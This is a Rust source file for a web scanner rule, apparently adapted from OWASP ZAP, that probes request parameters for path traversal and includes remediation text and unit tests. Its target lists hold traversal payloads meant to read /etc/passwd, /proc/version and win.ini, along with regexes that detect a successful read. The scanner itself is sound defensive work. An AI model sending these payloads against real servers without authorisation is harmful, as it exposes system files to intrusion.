//! Path Traversal (ZAP plugin 6).
//!
//! Ported and adapted from OWASP ZAP's `PathTraversalScanRule` (zap-extensions
//! `ascanrules`, Apache-2.0) by way of brainproxy's
//! `scan/active/rules/params/path_traversal.rs` (Apache-2.0). It sends payloads
//! that try to read a file or list a directory outside the web root and looks
//! for the tell-tale contents in a 200 response that the original page lacked.

use std::sync::LazyLock;

use oxytalon_model::{Confidence, Location, Severity};
use regex::Regex;

use crate::encode::unescape_html4;
use crate::policy::Strength;
use crate::probe::{BoxFuture, Response};
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};
use crate::verify::{Proof, ProofKind};

const DESCRIPTION: &str = "The Path Traversal attack technique allows an attacker access to files, directories and \
    commands that potentially reside outside the web document root directory. An attacker may manipulate a URL so the \
    web site executes or reveals the contents of arbitrary files on the web server.";
const SOLUTION: &str = "Validate file names against an allow list, limited to a known set of characters and \
    extensions. Map fixed input values (such as ids) to actual file names rather than taking a path from the client. \
    Canonicalize and then check the path stays within the intended directory. Run with least privilege.";
const REFERENCES: &[&str] = &[
    "https://owasp.org/www-community/attacks/Path_Traversal",
    "https://cwe.mitre.org/data/definitions/22.html",
];

static ALERT: AlertDef = AlertDef {
    alert_ref: "6",
    name: "Path Traversal",
    severity: Severity::High,
    confidence: Confidence::Medium,
    cwe: 22,
    wasc: 33,
    description: DESCRIPTION,
    solution: SOLUTION,
    references: REFERENCES,
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

/// *nix file reads, each with the matcher that proves it was read. Ordered
/// absolute first, then by climbing depth so the shallow traversals most file
/// inclusions need (DVWA's `?page=` is only a few directories deep) are tried
/// before the deepest, which many apps or middleboxes reject.
static NIX_FILE_TARGETS: &[(&str, &LazyLock<Regex>)] = &[
    ("/etc/passwd", &PASSWD),
    // `/proc/version` is read early (within the low/medium budget) because a
    // WAF commonly blocks requests carrying `/etc/passwd` outright: a scan that
    // tried only passwd variants would then find nothing, though the target is
    // vulnerable. `/proc/version` reads a different, rarely filtered file.
    ("/proc/version", &PROC),
    ("../../../etc/passwd", &PASSWD),
    ("../../../proc/version", &PROC),
    ("../../../../../../etc/passwd", &PASSWD),
    ("../../../../../../proc/version", &PROC),
    ("../../../../../../../../../etc/passwd", &PASSWD),
    (
        "../../../../../../../../../../../../../../../../etc/passwd",
        &PASSWD,
    ),
    (
        "/../../../../../../../../../../../../../../../../etc/passwd",
        &PASSWD,
    ),
    ("etc/passwd", &PASSWD),
    ("file:///etc/passwd", &PASSWD),
    ("file:///proc/version", &PROC),
];
static WIN_FILE_TARGETS: &[(&str, &LazyLock<Regex>)] = &[
    ("c:/Windows/win.ini", &WIN_INI),
    ("..\\..\\..\\Windows\\win.ini", &WIN_INI),
    ("..\\..\\..\\..\\..\\..\\Windows\\win.ini", &WIN_INI),
    ("../../../../../../Windows/win.ini", &WIN_INI),
    (
        "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\Windows\\win.ini",
        &WIN_INI,
    ),
    ("c:\\Windows\\win.ini", &WIN_INI),
    ("file:///c:/Windows/win.ini", &WIN_INI),
    ("Windows/win.ini", &WIN_INI),
];
const NIX_DIR_TARGETS: &[&str] = &[
    "/",
    "../../../../../../../../../../../../../../../../",
    "file:///",
];
const WIN_DIR_TARGETS: &[&str] = &[
    "c:/",
    "c:\\",
    "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\",
    "file:///c:/",
];

static PASSWD: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"root:.:0:0").unwrap());
static PROC: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"Linux version \d+\.\d+").unwrap());
static WIN_INI: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\[(fonts|extensions|mci extensions)\]").unwrap());
static NIX_DIRS: LazyLock<[Regex; 4]> = LazyLock::new(|| {
    ["etc", "boot", "tmp", "home"]
        .map(|d| Regex::new(&format!(r"(?i)(?:^|[^0-9A-Za-z_]){d}(?:[^0-9A-Za-z_]|$)")).unwrap())
});
static PROGRAM_FILES: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)Program\sFiles").unwrap());

/// What proves a file or directory was read.
#[derive(Clone, Copy)]
enum Matcher {
    File(&'static LazyLock<Regex>),
    NixDirs,
    WinDirs,
}

impl Matcher {
    fn find(self, contents: &str) -> Option<String> {
        match self {
            Matcher::File(re) => re.find(contents).map(|m| m.as_str().to_string()),
            Matcher::NixDirs => NIX_DIRS
                .iter()
                .all(|re| re.is_match(contents))
                .then(|| "etc".to_string()),
            Matcher::WinDirs => (contents.contains("Windows") && PROGRAM_FILES.is_match(contents))
                .then(|| "Windows".to_string()),
        }
    }
}

/// HTML responses are entity-decoded; others matched with their headers too.
fn contents_to_match(resp: &Response) -> String {
    if resp.content_type().contains("html") {
        unescape_html4(resp.body_str())
    } else {
        format!("{}{}", resp.head_text(), resp.body_str())
    }
}

pub struct PathTraversal;

impl ActiveRule for PathTraversal {
    fn id(&self) -> &'static str {
        "active/path-traversal"
    }
    fn name(&self) -> &'static str {
        "Path Traversal"
    }
    fn zap_plugin_id(&self) -> u32 {
        6
    }
    fn cwe(&self) -> u32 {
        22
    }
    fn wasc(&self) -> u32 {
        33
    }
    fn category(&self) -> Category {
        Category::Traversal
    }
    fn alerts(&self) -> &'static [&'static AlertDef] {
        &ALERTS
    }
    fn scope(&self) -> RuleScope {
        RuleScope::Param
    }
    fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
        Box::pin(async move { run(cx).await })
    }
}

/// (nix files, win files, nix dirs, win dirs) tried at each strength.
fn counts(s: Strength) -> (usize, usize, usize, usize) {
    match s {
        Strength::Low => (2, 1, 1, 1),
        Strength::Medium => (4, 2, 2, 2),
        Strength::High => (6, 4, 3, 3),
        Strength::Insane => (
            NIX_FILE_TARGETS.len(),
            WIN_FILE_TARGETS.len(),
            NIX_DIR_TARGETS.len(),
            WIN_DIR_TARGETS.len(),
        ),
    }
}

async fn run(cx: &Cx<'_>) {
    let (nix, win, nix_dir, win_dir) = counts(cx.strength());
    let base = contents_to_match(cx.base_response());

    for &(t, m) in &NIX_FILE_TARGETS[..nix] {
        if check(cx, t, Matcher::File(m), &base).await {
            return;
        }
    }
    for &(t, m) in &WIN_FILE_TARGETS[..win] {
        if check(cx, t, Matcher::File(m), &base).await {
            return;
        }
    }
    for t in &NIX_DIR_TARGETS[..nix_dir] {
        if check(cx, t, Matcher::NixDirs, &base).await {
            return;
        }
    }
    for t in &WIN_DIR_TARGETS[..win_dir] {
        if check(cx, t, Matcher::WinDirs, &base).await {
            return;
        }
    }
}

/// How to re-test a traversal: the payload again must show the same file
/// contents, and a benign value of the same length must not.
fn signature_proof(evidence: &str, value: &str) -> Option<Proof> {
    let mut p = Proof::new(ProofKind::Error {
        signatures: vec![regex::escape(evidence)],
    });
    p.payload = Some(value.to_string());
    p.check().ok().map(|()| p)
}

/// Send `value`; true when a finding was raised (or the scan stopped).
async fn check(cx: &Cx<'_>, value: &str, matcher: Matcher, base: &str) -> bool {
    if cx.stopped() {
        return true;
    }
    // Evidence already present without attacking: nothing to prove.
    if matcher.find(base).is_some() {
        return false;
    }
    let Ok(resp) = cx.send_payload(value).await else {
        return false;
    };
    if resp.status != 200 {
        return false;
    }
    let Some(evidence) = matcher.find(&contents_to_match(&resp)) else {
        return false;
    };
    let proof = signature_proof(&evidence, value);
    let finding = ALERT
        .raise(Some(cx.point().label()), evidence)
        .payload(value.to_string())
        .confidence(Confidence::Medium)
        .location(Location::ResponseBody)
        .other_info(format!(
            "The payload [{value}] made the application return contents that only appear when a file or directory \
             outside the web root is read."
        ));
    let finding = match proof {
        Some(p) => finding.proof(p),
        None => finding,
    };
    cx.report(finding, &resp);
    true
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::points::{PointKind, PointOptions, points};
    use crate::policy::Threshold;
    use crate::probe::{FakeProbe, ProbeError};

    fn text(status: u16, body: &str) -> Response {
        let mut r = Response::new(
            status,
            vec![("Content-Type".into(), "text/plain".into())],
            body.as_bytes().to_vec(),
        );
        r.raw = format!("HTTP/1.1 {status} X\r\n\r\n{body}").into_bytes();
        r
    }

    fn file(raw: &[u8]) -> String {
        let t = crate::raw::target(raw);
        let q = t.split_once('?').map(|(_, q)| q).unwrap_or("");
        q.split('&')
            .find_map(|p| p.strip_prefix("file="))
            .map(crate::encode::url_decode)
            .unwrap_or_default()
    }

    async fn scan(
        answer: impl Fn(&[u8]) -> Result<Response, ProbeError> + Send + Sync + 'static,
    ) -> usize {
        let raw = b"GET /download?file=report.txt HTTP/1.1\r\nHost: h\r\n\r\n".to_vec();
        let point = points(&raw, &PointOptions::default())
            .into_iter()
            .find(|p| p.kind == PointKind::Query)
            .unwrap();
        let probe = FakeProbe::new(answer);
        let cx = Cx::new(
            &probe,
            raw,
            text(200, "report body"),
            Some(point),
            Strength::High,
            Threshold::Low,
        );
        run(&cx).await;
        cx.take_findings().len()
    }

    #[tokio::test]
    async fn reads_passwd_through_traversal() {
        let n = scan(|raw| {
            let f = file(raw);
            // A naive file server that resolves ../ and reads the file.
            if f.replace('\\', "/").ends_with("etc/passwd") {
                Ok(text(
                    200,
                    "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin",
                ))
            } else {
                Ok(text(404, "not found"))
            }
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn reads_passwd_at_a_shallow_depth() {
        // A file inclusion rooted a few directories deep: it serves the file
        // through a short traversal but rejects an absolute path and a climb so
        // deep it leaves the filesystem root (resolving to a missing path). The
        // old list tried only an absolute read and a 16-deep climb, so it
        // missed this; the added shallow depths find it.
        let n = scan(|raw| {
            let f = file(raw).replace('\\', "/");
            let shallow = f.starts_with("../../../")
                && !f.starts_with("../../../../../../../../../")
                && f.ends_with("etc/passwd");
            if shallow {
                Ok(text(200, "root:x:0:0:root:/root:/bin/bash"))
            } else {
                Ok(text(404, "not found"))
            }
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn safe_server_is_not_flagged() {
        // Every unknown path is a 404; nothing leaks a file.
        let n = scan(|_raw| Ok(text(404, "not found"))).await;
        assert_eq!(n, 0);
    }

    #[tokio::test]
    async fn echoed_path_is_not_a_finding() {
        // The app echoes the requested path but never reads it: no passwd-like
        // contents, so no finding even though it reflects "etc/passwd".
        let n = scan(|raw| Ok(text(200, &format!("You asked for {}", file(raw))))).await;
        assert_eq!(n, 0);
    }
}
